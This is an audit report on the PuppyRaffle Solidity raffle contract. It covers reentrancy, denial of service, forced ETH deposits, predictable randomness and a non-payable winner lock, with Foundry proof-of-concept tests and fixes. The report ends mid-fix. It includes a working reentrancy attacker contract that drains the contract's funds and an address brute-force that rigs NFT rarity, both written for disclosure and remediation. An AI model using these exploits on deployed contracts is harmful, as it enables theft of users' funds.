---
title: 4-Puppy-Raffle Audit Report
author: Rionaldi
date: September 30, 2025
header-includes:
  - \usepackage{titling}
  - \usepackage{graphicx}
---

\begin{titlepage}
    \centering
    \begin{figure}[h]
        \centering
        \includegraphics[width=0.5\textwidth]{logo.pdf}
    \end{figure}
    \vspace*{2cm}
    {\Huge\bfseries 4-Puppy-Raffle Audit Report\par}
    \vspace{1cm}
    {\Large Version 1.0\par}
    \vspace{2cm}
    {\Large\itshape Rionaldi\par}
    \vfill
    {\large \today\par}
\end{titlepage}

\maketitle

# Table of Contents

# Protocol Summary

Puppy Raffle is a raffle system where participants can purchase tickets to win a puppy NFT. The winner is chosen pseudo-randomly after a specified duration, receiving both the NFT and a majority of the prize pool, with a portion of the proceeds directed to a fee address.

# Disclaimer

This report is provided for educational and informational purposes only. The information contained herein is not intended to be, and should not be construed as, legal, financial, or investment advice. The contents of this report are based on the information available at the time of the audit and may not be complete or accurate. The authors of this report disclaim any and all liability for any loss or damage of any kind, whether direct, indirect, or consequential, arising out of or in connection with the use of this report or its contents.

# Risk Classification

|            |        | Impact |        |     |
| ---------- | ------ | ------ | ------ | --- |
|            |        | High   | Medium | Low |
|            | High   | H      | H/M    | M   |
| Likelihood | Medium | H/M    | M      | M/L |
|            | Low    | M      | M/L    | L   |

We use the [CodeHawks](https://docs.codehawks.com/hawks-auditors/how-to-evaluate-a-finding-severity) severity matrix to determine severity. See the documentation for more details.

# Audit Details

## Scope

The scope of this audit is limited to `PuppyRaffle.sol` 
contract at `e30d199697bbc822b646d76533b66b7d529b8ef5` commit hash

- **File:** `src/PuppyRaffle.sol`

## Roles

  * **Owner** - Deployer of the protocol, has the power to change the wallet address to which fees are sent through the `changeFeeAddress` function.
  * **Player** - Participant of the raffle, has the power to enter the raffle with the `enterRaffle` function and refund value through `refund` function.

# Executive Summary

The audit has identified several critical vulnerabilities, including reentrancy, denial of service (DoS), and the use of insecure sources for randomness. Additionally, potential issues such as integer overflow, unsafe type casting, and logic errors have been noted. This report will break down these findings in detail and provide recommendations for remediation.

## Issues Found

| ID     | Title                                                                                                                                                                         | Severity              |
| ------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------- |
| H-1    | Calling external call before changing state in `PuppyRaffle::refund` is a potential Reentrancy attack, draining all funds in the contract                                     | **High**              |
| H-2    | Predictable RNG allows attackers to mint specific rarities                                                                                                                    | **High**              |
| H-3    | Raffle can be permanently blocked if a non-payable contract wins                                                                                                              | **High**              |
| M-1    | Looping through players array to check for duplicates in `PuppyRaffle::enterRaffle` is a potential denial of service (DoS) attack, incrementing gas costs for future entrants | **Medium**            |
| M-2    | Forced ETH deposit can break the 'withdrawFees' function                                                                                                                      | **Medium**            |
| M-3    | Winner Selection Can Revert, Stalling the Raffle                                                                                                                              | **Medium**            |
| L-1    | Missing Event for Winner Selection                                                                                                                                            | **Low**               |
| L-2    | Unsafe Type-Casting: In selectWinner, the fee is down-casted from a uint256 to a uint64                                                                                       | **Low**               |
| GAS-1  | Unused function `_isActivePlayer()` increases deployment cost                                                                                                                 | **Gas/Informational** |
| GAS-2  | `_baseURI` can be a constant                                                                                                                                                  | **Gas/Informational** |
| INFO-1 | Floating Pragma Version                                                                                                                                                       | **Gas/Informational** |

# Detailed Findings

## [M-1] Looping through players array to check for duplicates in `PuppyRaffle::enterRaffle` is a potential denial of service (DoS) attack, incrementing gas costs for future entrants

**Description:**
The `PuppyRaffle::enterRaffle` function checks for duplicate players by iterating through the players array with a nested loop.

```javascript
        // Check for duplicates
        // @audit DoS potential
@>        for (uint256 i = 0; i < players.length - 1; i++) {
            for (uint256 j = i + 1; j < players.length; j++) {
                require(
                    players[i] != players[j],
                    "PuppyRaffle: Duplicate player"
                );
            }
        }
```

An attacker can exploit this by submitting a single transaction with a large array of unique addresses. This will significantly increase the size of the players array. Consequently, any subsequent call to `PuppyRaffle::enterRaffle`, even by a legitimate user trying to add a single player, will trigger the computationally expensive nested loop. The gas required to execute this check will grow exponentially and can easily be pushed beyond the block gas limit, causing all future transactions to the `PuppyRaffle::enterRaffle` function to fail.

**Impact:**
This vulnerability allows an attacker to permanently block the `PuppyRaffle::enterRaffle` function, making it impossible for any user to enter the raffle. The core functionality of the contract is rendered unusable, leading to a permanent Denial of Service (DoS).

**Proof of Concept:**

If we have 2 sets of 100 players enter, the gas cost wil be as such:

```bash
Ran 1 test for test/PuppyRaffleTestAudit.t.sol:PuppyRaffleTestAudit
[PASS] testDenialOfService() (gas: 25556462)
Logs:
  Gas used first 100 players: 6522132
  Gas used second 100 players: 18996475
```

<details>
<summary> Proof of Code </summary>

```javascript
    function testDenialOfService() public {
        vm.txGasPrice(1);
        uint256 bloatPlayerCount = 100;
        uint256 STARTING_USER_ADDRESS = 0x100;
        address[] memory bloatPlayers = new address[](bloatPlayerCount);
        for (uint256 i = 0; i < bloatPlayerCount; i++) {
            // Create unique addresses for the attacker's entries
            bloatPlayers[i] = address(uint160(STARTING_USER_ADDRESS + i));
        }

        uint256 gasStart = gasleft();

        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * bloatPlayerCount
        }(bloatPlayers);

        uint256 gasEnd = gasleft();
        uint256 gasUsedFirst = (gasStart - gasEnd) * tx.gasprice;
        console.log("Gas used first 100 players:", gasUsedFirst);

        // Next 100 players
        address[] memory secondPlayers = new address[](bloatPlayerCount);
        for (uint256 i = 0; i < bloatPlayerCount; i++) {
            secondPlayers[i] = address(uint160(bloatPlayerCount + i));
        }
        uint256 gasStartSecond = gasleft();

        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * bloatPlayers.length
        }(secondPlayers);

        uint256 gasEndSecond = gasleft();
        uint256 gasUsedSecond = (gasStartSecond - gasEndSecond) * tx.gasprice;
        console.log("Gas used second 100 players:", gasUsedSecond);

        assert(gasUsedFirst < gasUsedSecond);
    }
```

</details>

**Recommended Mitigation:**
The nested loop for duplicate checks should be removed entirely. Instead, use a mapping to keep track of addresses that have already entered. Checking for existence in a mapping is an `O(1)` operation, which has a constant low gas cost regardless of the number of players.

## [H-1] Calling external call before changing state in `PuppyRaffle::refund` is a potential Reentrancy attack, draining all funds in the contract

**Description:**

The `PuppyRaffle::refund` function allow users to refund their ticket and get the money back. However, there's an issue in this function:

```javascript
    // @audit Reentrancy potential
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(
            playerAddress == msg.sender,
            "PuppyRaffle: Only the player can refund"
        );
        require(
            playerAddress != address(0),
            "PuppyRaffle: Player already refunded, or is not active"
        );

@>        payable(msg.sender).sendValue(entranceFee);

        players[playerIndex] = address(0);
        emit RaffleRefunded(playerAddress);
    }
```

This function calls `payable(msg.sender).sendValue(entranceFee);` then change the state `players[playerIndex] = address(0);`. The attacker can exploit this by using `receive()` or `fallback()` function

**Impact:**

Drain all funds in the contract

**Proof of Concept:**

Suppose there's 4 players that had entered the raffle. The contract's balance should have 4 ETH (Assume the `entranceFee` sets to 1 ETH).

<details>
<summary> Attack Contract </summary>

```javascript
contract ReentrancyAttacker {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee;
    uint256 attackerIndex;

    constructor(PuppyRaffle _puppyRaffle) {
        puppyRaffle = _puppyRaffle;
        entranceFee = puppyRaffle.entranceFee();
    }

    function attack() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackerIndex);
    }

    receive() external payable {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }
    }
}
```

</details>

<details>
<summary> Test the Reentrancy Vulnerability at 'PuppyRaffle::refund()' function </summary>

```javascript
    function testReentrancyRefund() public playersEntered {
        ReentrancyAttacker attackerContract = new ReentrancyAttacker(
            puppyRaffle
        );
        address attackUser = makeAddr("attackerUser");
        vm.deal(attackUser, 1 ether);

        uint256 startingAttackContractBalance = address(attackerContract)
            .balance;
        uint256 startingPuppyRaffleBalance = address(puppyRaffle).balance;

        // Attack
        vm.startPrank(attackUser);
        attackerContract.attack{value: entranceFee}();

        console.log(
            "Starting attack contract balance:",
            startingAttackContractBalance
        );
        console.log(
            "Starting puppy raffle balance:",
            startingPuppyRaffleBalance
        );

        // Check balances after attack
        console.log(
            "Ending attack contract balance:",
            address(attackerContract).balance
        );
        console.log(
            "Ending puppy raffle balance:",
            address(puppyRaffle).balance
        );
    }
```

</details>

Result:

```bash
Ran 1 test for test/PuppyRaffleTestAudit.t.sol:PuppyRaffleTestAudit
[PASS] testReentrancyRefund() (gas: 633480)
Logs:
  Starting attack contract balance: 0
  Starting puppy raffle balance: 4000000000000000000
  Ending attack contract balance: 5000000000000000000
  Ending puppy raffle balance: 0
```

**Recommended Mitigation:**

Follow Check, Effect, Interaction (CEI) pattern. Change the state variable first then do external call.

```diff
- payable(msg.sender).sendValue(entranceFee);
- players[playerIndex] = address(0);

+ players[playerIndex] = address(0);
+ payable(msg.sender).sendValue(entranceFee);
```

## [M-2] Forced ETH deposit can break the 'withdrawFees' function

**Description:**
The `withdrawFees` function is designed to allow the owner to withdraw accumulated fees. It includes a check to ensure that the contract's balance is exactly equal to the `totalFees` collected.

```solidity
    function withdrawFees() external {
        // @audit this can be made to revert forever if we force send ETH via selfdestruct
@>      require(
            address(this).balance == uint256(totalFees),
            "PuppyRaffle: There are currently players active!"
        );
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success, ) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

However, it's possible for an attacker to forcibly send ETH to the contract by using `selfdestruct(payable(address(puppyRaffle)))`. This will increase the contract's balance, causing the `address(this).balance == uint256(totalFees)` check to fail permanently.

**Impact:**
This vulnerability leads to a permanent denial of service for the `withdrawFees` function. The owner of the contract will be unable to withdraw any collected fees, resulting in a loss of funds for the protocol.

**Proof of Concept:**
An attacker can deploy a contract that self-destructs and sends its ETH balance to the `PuppyRaffle` contract. This makes the `withdrawFees` function unusable, as demonstrated in the `testIsForcedReceivedETHCouldRuin_totalAmountCollected` test.

<details>
<summary> Proof of Code </summary>

```javascript
    function testIsForcedReceivedETHCouldRuin_totalAmountCollected()
        public
        playersEntered
    {
        address attackerUser = makeAddr("attacker");
        address victim = makeAddr("victim");
        vm.deal(attackerUser, 1 ether);
        vm.startPrank(attackerUser);
        SelfDestructAttack attacker = new SelfDestructAttack{value: 1 ether}(
            puppyRaffle
        );

        console.log(
            "Initial balance before self-destruct",
            address(puppyRaffle).balance
        );
        attacker.destroyThisContract();
        vm.stopPrank();
        console.log(
            "Victim balance after self-destruct",
            address(puppyRaffle).balance
        );

        vm.startPrank(victim);
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
        vm.stopPrank();
        console.log(
            "Balance after withdrawFees function called",
            address(puppyRaffle).balance
        );
    }
```

</details>

Run the code:
` forge test --mt testIsForcedReceivedETHCouldRuin_totalAmountCollected -vvv`

Result: 
```bash
Ran 1 test for test/PuppyRaffleTestAudit.t.sol:PuppyRaffleTestAudit
[PASS] testIsForcedReceivedETHCouldRuin_totalAmountCollected() (gas: 261704)
Logs:
  Initial balance before self-destruct 4000000000000000000
  Victim balance after self-destruct 5000000000000000000
  Balance after withdrawFees function called 5000000000000000000

Traces:
  [261704] PuppyRaffleTestAudit::testIsForcedReceivedETHCouldRuin_totalAmountCollected()
      |- [121825] PuppyRaffle::enterRaffle{value: 4000000000000000000}([0x0000000000000000000000000000000000000001, 0x0000000000000000000000000000000000000002, 0x0000000000000000000000000000000000000003, 0x0000000000000000000000000000000000000004])
      |     |- emit RaffleEnter(newPlayers: [0x0000000000000000000000000000000000000001, 0x0000000000000000000000000000000000000002, 0x0000000000000000000000000000000000000003, 0x0000000000000000000000000000000000000004])
      |     `- ← [Stop]
      |- [0] VM::addr(<pk>) [staticcall]
      |     `- ← [Return] attacker: [0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e]
      |- [0] VM::label(attacker: [0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e], "attacker")
      |     `- ← [Return]
      |- [0] VM::addr(<pk>) [staticcall]
      |     `- ← [Return] victim: [0x131f15F1fD1024551542390614B6c7e210A911AF]
      |- [0] VM::label(victim: [0x131f15F1fD1024551542390614B6c7e210A911AF], "victim")
      |     `- ← [Return]
      |- [0] VM::deal(attacker: [0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e], 1000000000000000000 [1e18])
      |     `- ← [Return]
      |- [0] VM::startPrank(attacker: [0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e])
      |     `- ← [Return]
      |- [57147] → new SelfDestructAttack@0x959951c51b3e4B4eaa55a13D1d761e14Ad0A1d6a
      |     `- ← [Return] 174 bytes of code
      |- [0] console::log("Initial balance before self-destruct", 4000000000000000000 [4e18]) [staticcall]
      |     `- ← [Stop]
      |- [5282] SelfDestructAttack::destroyThisContract()
      |     `- ← [SelfDestruct]
      |- [0] VM::stopPrank()
      |     `- ← [Return]
      |- [0] console::log("Victim balance after self-destruct", 5000000000000000000 [5e18]) [staticcall]
      |     `- ← [Stop]
      |- [0] VM::startPrank(victim: [0x131f15F1fD1024551542390614B6c7e210A911AF])
      |     `- ← [Return]
      |- [0] VM::expectRevert(custom error 0xf28dceb3:  0PuppyRaffle: There are currently players active!)
      |     `- ← [Return]
      |- [2529] PuppyRaffle::withdrawFees()
      |     `- ← [Revert] PuppyRaffle: There are currently players active!
      |- [0] VM::stopPrank()
      |     `- ← [Return]
      |- [0] console::log("Balance after withdrawFees function called", 5000000000000000000 [5e18]) [staticcall]
      |     `- ← [Stop]
      `- ← [Stop]

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 1.31ms (418.46µs CPU time)
```

**Recommended Mitigation:**
The `withdrawFees` function should not rely on `address(this).balance`. A better approach is to check if there are active players.

```diff
-       require(
-           address(this).balance == uint256(totalFees),
-           "PuppyRaffle: There are currently players active!"
-       );
+       require(players.length == 0, "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success, ) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
```

## [GAS-1] Unused function `_isActivePlayer()` increases deployment cost

**Description:**
The internal function `_isActivePlayer()` is defined in the `PuppyRaffle` contract but is never called within the contract.

```solidity
    /// @notice this function will return true if the msg.sender is an active player
    // @audit dead code!!!
@>  function _isActivePlayer() internal view returns (bool) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == msg.sender) {
                return true;
            }
        }
        return false;
    }
```

**Impact:**
Including unused code increases the contract's size, which leads to higher gas costs during deployment. While it doesn't affect runtime execution, it's a best practice to remove dead code to optimize deployment costs and improve code clarity. This is considered an informational or gas-saving finding.

**Recommended Mitigation:**
Remove the `_isActivePlayer()` function from the contract to save on deployment gas costs and improve code maintainability.

## [M-3] Winner Selection Can Revert, Stalling the Raffle

**Description:**
The `selectWinner` function chooses a winner from the `players` array using a random index. However, the `refund` function does not remove players from the array but instead replaces their address with `address(0)`.

```solidity
    function selectWinner() external {
        // ...
        uint256 winnerIndex = uint256(
            keccak256(
                abi.encodePacked(msg.sender, block.timestamp, block.difficulty)
            )
        ) % players.length;
        address winner = players[winnerIndex]; // `winner` can be `address(0)`
        // ...
        _safeMint(winner, tokenId); // This will revert if winner is address(0)
    }
```

If the randomly selected `winnerIndex` points to an entry that has been zeroed out by a refund, the `winner` will be `address(0)`. The subsequent call to `_safeMint(winner, tokenId)` will revert, as minting to the zero address is disallowed by the ERC721 standard.

**Impact:**
This flaw can cause the `selectWinner` function to revert repeatedly, effectively stalling the raffle. The raffle cannot conclude until a transaction successfully selects a non-refunded player. While funds are not lost, this can indefinitely block the core functionality of the contract.

**Proof of Concept:**
Anyone who call refund function will replace it's address in `players` array to `address(0)`. Suppose Bob has enter the raffle, he decided to refund his money by calling `refund` function. After refund, Bob receives his money and quit the raffle. Under the hood, Bob's address changed by `address(0)` not deleted. By accident, Bob's address index has selected by `selectWinner` function and concluded as a winner. Because of `_safeMint(winner, tokenId)` function cannot work with `address(0)`, so the `selectWinner` function will revert. This attack will be demonstrated in `test_WinnerSelectionCanRevertAndStallingTheRaffle` function. 

<details>
<summary>Proof of Code</summary>

```javascript
    function test_WinnerSelectionCanRevertAndStallingTheRaffle()
        public
        playersEntered
    {
        vm.startPrank(playerOne);
        puppyRaffle.refund(puppyRaffle.getActivePlayerIndex(playerOne));
        vm.stopPrank();
        // Then, selectWinner function would revert
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        vm.expectRevert();
        puppyRaffle.selectWinner();
    }
```

</details>

Run the code:
`forge test --mt test_WinnerSelectionCanRevertAndStallingTheRaffle -vvvv`

Result:

```bash
Ran 1 test for test/PuppyRaffleTestAudit.t.sol:PuppyRaffleTestAudit
[PASS] test_WinnerSelectionCanRevertAndStallingTheRaffle() (gas: 225826)
Traces:
  [287548] PuppyRaffleTestAudit::test_WinnerSelectionCanRevertAndStallingTheRaffle()
      |- [121825] PuppyRaffle::enterRaffle{value: 4000000000000000000}([0x0000000000000000000000000000000000000001, 0x0000000000000000000000000000000000000002, 0x0000000000000000000000000000000000000003, 0x0000000000000000000000000000000000000004])
      |     |- emit RaffleEnter(newPlayers: [0x0000000000000000000000000000000000000001, 0x0000000000000000000000000000000000000002, 0x0000000000000000000000000000000000000003, 0x0000000000000000000000000000000000000004])
      |     `- ← [Stop]
      |- [0] VM::startPrank(ECRecover: [0x0000000000000000000000000000000000000001])
      |     `- ← [Return]
      |- [862] PuppyRaffle::getActivePlayerIndex(ECRecover: [0x0000000000000000000000000000000000000001]) [staticcall]
      |     `- ← [Return] 0
      |- [37281] PuppyRaffle::refund(0)
      |     |- [3000] ECRecover::fallback{value: 1000000000000000000}()
      |     |     `- ← [Return]
      |     |- emit RaffleRefunded(player: ECRecover: [0x0000000000000000000000000000000000000001])
      |     `- ← [Stop]
      |- [0] VM::stopPrank()
      |     `- ← [Return]
      |- [0] VM::warp(86402 [8.64e4])
      |     `- ← [Return]
      |- [0] VM::roll(2)
      |     `- ← [Return]
      |- [0] VM::expectRevert(custom error 0xf4844814)
      |     `- ← [Return]
      |- [93602] PuppyRaffle::selectWinner()
      |     |- [0] PRECOMPILES::identity{value: 3200000000000000000}(0x)
      |     |     `- ← [OutOfFunds]
      |     `- ← [Revert] PuppyRaffle: Failed to send prize pool to winner
      `- ← [Stop]

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 1.65ms (320.46µs CPU time)

Ran 1 test suite in 13.18ms (1.65ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

**Recommended Mitigation:**
Implement a mechanism to ensure a valid, non-zero address is selected as the winner. A simple fix is to check if the winner is `address(0)` and revert with a custom error, or re-roll the selection. A more gas-efficient solution would be to compact the `players` array after a refund, though this introduces its own complexities.

```diff
    function selectWinner() external {
        // ...
        uint256 winnerIndex = ... % players.length;
        address winner = players[winnerIndex];
+       require(winner != address(0), "PuppyRaffle: No winner selected, please try again");
        // ...
        _safeMint(winner, tokenId);
    }
```

## [L-1] Missing Event for Winner Selection

**Description:**
The `selectWinner` function is the most critical state-changing function in the contract, but it does not emit an event to log the outcome. Off-chain services and users have no reliable way to be notified of who won, how much they won, and which `tokenId` they received.

**Impact:**
The lack of an event makes it harder to build a transparent and trustworthy system. Users and dApp front-ends must resort to polling the contract's state (`previousWinner`) to determine the outcome, which is inefficient and less reliable.

**Recommended Mitigation:**
Add an event that is emitted when a winner is selected.

```diff
+   event RaffleWinner(address indexed winner, uint256 prizePool, uint256 indexed tokenId);

    function selectWinner() external {
        // ...
        _safeMint(winner, tokenId);
+       emit RaffleWinner(winner, prizePool, tokenId);
    }
```
## [H-2] Predictable RNG allows attackers to mint specific rarities

**Description:**
The Random Number Generation (RNG) for determining token rarity in the `selectWinner` function is weak and predictable. It is calculated using `keccak256(abi.encodePacked(msg.sender, block.difficulty))`.

```solidity
        uint256 rarity = uint256(
            // @audit predictable RNG
            keccak256(abi.encodePacked(msg.sender, block.difficulty))
        ) % 100;
```

Both `msg.sender` and `block.difficulty` (especially on PoS chains) are known or can be manipulated by an attacker. An attacker can pre-compute an address that, when used as `msg.sender`, will produce a hash that results in a legendary rarity. They can create a new wallet with that specific address and use it to enter and win the raffle.

**Impact:**
This vulnerability breaks the fairness of the raffle. An attacker can guarantee they will receive a legendary (or any desired rarity) NFT, undermining the value proposition for all other participants. This compromises the integrity of the raffle.

**Proof of Concept:**
The `test_PredictableRNGFormula` test demonstrates this attack. It iterates through potential addresses until it finds one that will produce a legendary rarity when combined with the current `block.difficulty`. It then enters the raffle with this address and successfully mints a legendary NFT.

<details>
<summary> Proof of Code </summary>

```javascript
    function test_PredictableRNGFormula() public playersEntered {
        // brute force to find an address that gives rarity > 95
        address attackerBase = makeAddr("attacker");
        uint256 targetRarity = 96; // At least 96 for legendary
        address attackerWithLegendaryRarity;
        uint256 legendaryRarity;

        // Try different addresses by incrementing a value until we find one that gives legendary rarity
        for (uint256 i = 0; i < 1000; i++) {
            // Create a deterministic but different address for each attempt
            address potentialAttacker = address(
                uint160(uint256(keccak256(abi.encodePacked(attackerBase, i))))
            );

            // Calculate what the rarity would be
            uint256 rarity = uint256(
                keccak256(abi.encodePacked(potentialAttacker, block.difficulty))
            ) % 100;

            // If we found a legendary one, save it and break
            if (rarity >= targetRarity) {
                attackerWithLegendaryRarity = potentialAttacker;
                legendaryRarity = rarity;
                break;
            }
        }

        // Ensure we found a legendary address
        assertTrue(
            legendaryRarity >= targetRarity,
            "Could not find address with legendary rarity"
        );

        // Now use this address to enter the raffle
        address[] memory players = new address[](1);
        players[0] = attackerWithLegendaryRarity;

        vm.startPrank(attackerWithLegendaryRarity);
        vm.deal(attackerWithLegendaryRarity, 10 ether);
        puppyRaffle.enterRaffle{value: puppyRaffle.entranceFee()}(players);

        // Calculate and log the predicted rarity
        uint256 predictedRarity = uint256(
            keccak256(
                abi.encodePacked(attackerWithLegendaryRarity, block.difficulty)
            )
        ) % 100;

        console.log("Attacker address:", attackerWithLegendaryRarity);
        console.log("Predicted legendary rarity:", predictedRarity);

        // Verify
        assertEq(predictedRarity, legendaryRarity);
        assertTrue(predictedRarity >= targetRarity);

        // Complete the raffle to verify
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Check if the NFT is actually legendary
        uint256 tokenId = 0; // First NFT minted has ID 0
        uint256 actualRarity = puppyRaffle.tokenIdToRarity(tokenId);
        console.log("Actual NFT rarity:", actualRarity);

        // Verify it's legendary (should be 5, which is LEGENDARY_RARITY)
        assertEq(
            actualRarity,
            puppyRaffle.LEGENDARY_RARITY(),
            "NFT is not legendary"
        );

        // Additional verification - check who owns the NFT
        address nftOwner = puppyRaffle.ownerOf(tokenId);
        assertEq(
            nftOwner,
            attackerWithLegendaryRarity,
            "Attacker did not receive the NFT"
        );
        vm.stopPrank();
    }
```
</details>

Run the code: `forge test --mt test_PredictableRNGFormula -vvvv`

Result:

```bash
Ran 1 test for test/PuppyRaffleTestAudit.t.sol:PuppyRaffleTestAudit
[PASS] test_PredictableRNGFormula() (gas: 323644)
Logs:
  Attacker address: 0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E
  Predicted legendary rarity: 96
  Actual NFT rarity: 5

Traces:
  [409820] PuppyRaffleTestAudit::test_PredictableRNGFormula()
      |- [121825] PuppyRaffle::enterRaffle{value: 4000000000000000000}([0x0000000000000000000000000000000000000001, 0x0000000000000000000000000000000000000002, 0x0000000000000000000000000000000000000003, 0x0000000000000000000000000000000000000004])
      |     |- emit RaffleEnter(newPlayers: [0x0000000000000000000000000000000000000001, 0x0000000000000000000000000000000000000002, 0x0000000000000000000000000000000000000003, 0x0000000000000000000000000000000000000004])
      |     `- ← [Stop]
      |- [0] VM::addr(<pk>) [staticcall]
      |     `- ← [Return] attacker: [0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e]
      |- [0] VM::label(attacker: [0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e], "attacker")
      |     `- ← [Return]
      |- [0] VM::assertTrue(true, "Could not find address with legendary rarity") [staticcall]
      |     `- ← [Return]
      |- [0] VM::startPrank(0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E)
      |     `- ← [Return]
      |- [0] VM::deal(0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E, 10000000000000000000 [1e19])
      |     `- ← [Return]
      |- [251] PuppyRaffle::entranceFee() [staticcall]
      |     `- ← [Return] 1000000000000000000 [1e18]
      |- [34804] PuppyRaffle::enterRaffle{value: 1000000000000000000}([0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E])
      |     |- emit RaffleEnter(newPlayers: [0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E])
      |     `- ← [Stop]
      |- [0] console::log("Attacker address:", 0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E) [staticcall]
      |     `- ← [Stop]
      |- [0] console::log("Predicted legendary rarity:", 96) [staticcall]
      |     `- ← [Stop]
      |- [0] VM::assertEq(96, 96) [staticcall]
      |     `- ← [Return]
      |- [0] VM::assertTrue(true) [staticcall]
      |     `- ← [Return]
      |- [0] VM::warp(86402 [8.64e4])
      |     `- ← [Return]
      |- [0] VM::roll(2)
      |     `- ← [Return]
      |- [185836] PuppyRaffle::selectWinner()
      |     |- [0] 0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E::fallback{value: 4000000000000000000}()
      |     |     `- ← [Stop]
      |     |- emit Transfer(from: 0x0000000000000000000000000000000000000000, to: 0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E, tokenId: 0)
      |     `- ← [Stop]
      |- [531] PuppyRaffle::tokenIdToRarity(0) [staticcall]
      |     `- ← [Return] 5
      |- [0] console::log("Actual NFT rarity:", 5) [staticcall]
      |     `- ← [Stop]
      |- [294] PuppyRaffle::LEGENDARY_RARITY() [staticcall]
      |     `- ← [Return] 5
      |- [0] VM::assertEq(5, 5, "NFT is not legendary") [staticcall]
      |     `- ← [Return]
      |- [1184] PuppyRaffle::ownerOf(0) [staticcall]
      |     `- ← [Return] 0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E
      |- [0] VM::assertEq(0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E, 0xD2aEd6f56bb86DB3C0b8c299bddb45189aEa656E, "Attacker did not receive the NFT") [staticcall]
      |     `- ← [Return]
      |- [0] VM::stopPrank()
      |     `- ← [Return]
      `- ← [Stop]

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 3.34ms (1.18ms CPU time)
```

**Recommended Mitigation:**
Do not use `block.difficulty` or `msg.sender` for randomness. The best practice is to use a provably random source like Chainlink VRF.

If an external oracle is not an option, a commit-reveal scheme can be used, but this adds significant complexity. A simpler (but still not fully secure) improvement would be to hash more unpredictable, future-based values. However, Chainlink VRF is the industry standard for this problem.

## [H-3] Raffle can be permanently blocked if a non-payable contract wins

**Description:**
The `selectWinner` function transfers the prize pool to the winner using a low-level `.call`.

```solidity
        (bool success, ) = winner.call{value: prizePool}("");
        require(success, "PuppyRaffle: Failed to send prize pool to winner");
```

If the selected `winner` is a smart contract that does not have a `receive()` or a `payable fallback()` function, the ETH transfer will fail. This will cause the `require(success, ...)` check to fail, reverting the entire `selectWinner` transaction.

**Impact:**
This vulnerability can lead to a permanent Denial of Service (DoS) for the raffle. If a non-payable contract enters and wins the raffle, the `selectWinner` function will revert every time it is called. It will be impossible to select a new winner or conclude the raffle. All funds from that raffle round will be permanently locked in the contract. An attacker could intentionally deploy a non-payable contract and enter it into the raffle to grief the protocol.

**Proof of Concept:**
An attacker can deploy a simple contract without a `receive` or `fallback` function and enter it into the raffle.

<details>
<summary> Proof of Code</summary>

```javascript
    function test_NonReceivableAddressWinsAndLockTheContract(
        uint256 _a,
        uint256 _b,
        uint256 _c,
        uint256 _d
    ) public {
        uint256 a = bound(_a, 1, type(uint256).max);
        uint256 b = bound(_b, 1, type(uint256).max);
        uint256 c = bound(_c, 1, type(uint256).max);
        uint256 d = bound(_d, 1, type(uint256).max);
        vm.assume(a != b);
        vm.assume(a != c);
        vm.assume(a != d);
        vm.assume(b != c);
        vm.assume(b != d);
        vm.assume(c != d);
        address[] memory players = new address[](4);
        players[0] = address(uint160(a));
        players[1] = address(uint160(b));
        players[2] = address(uint160(c));
        players[3] = address(uint160(d));
        puppyRaffle.enterRaffle{
            value: puppyRaffle.entranceFee() * players.length
        }(players);
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();
    }
```

</details>

If this `NonPayable` contract is selected as the winner, the `winner.call{value: prizePool}` will fail, and `selectWinner` will always revert. The `test_NonReceivableAddressWinsAndLockTheContract` test in the audit suite fuzzes player addresses, and if one of them happens to be a contract without a payable fallback that gets selected as a winner, the test will fail, demonstrating this lock.

**Recommended Mitigation:**
Implement a pull-over-push pattern for prize distribution. Instead of force-sending ETH to the winner, record the prize amount owed to them in a mapping and have them call a `claimPrize` function to withdraw it.

```diff
+   mapping(address => uint256) public pendingWithdrawals;

    function selectWinner() external {
        // ...
-       (bool success, ) = winner.call{value: prizePool}("");
-       require(success, "PuppyRaffle: Failed to send prize pool to winner");
+       pendingWithdrawals[winner] += prizePool;
        _safeMint(winner, tokenId);
        // Add event to notify winner
    }

+   function claimPrize() external {
+       uint256 amount = pendingWithdrawals[msg.sender];
+       require(amount > 0, "No prize to claim");
+       pendingWithdrawals[msg.sender] = 0;
+       (bool success, ) = msg.sender.call{value: amount}("");
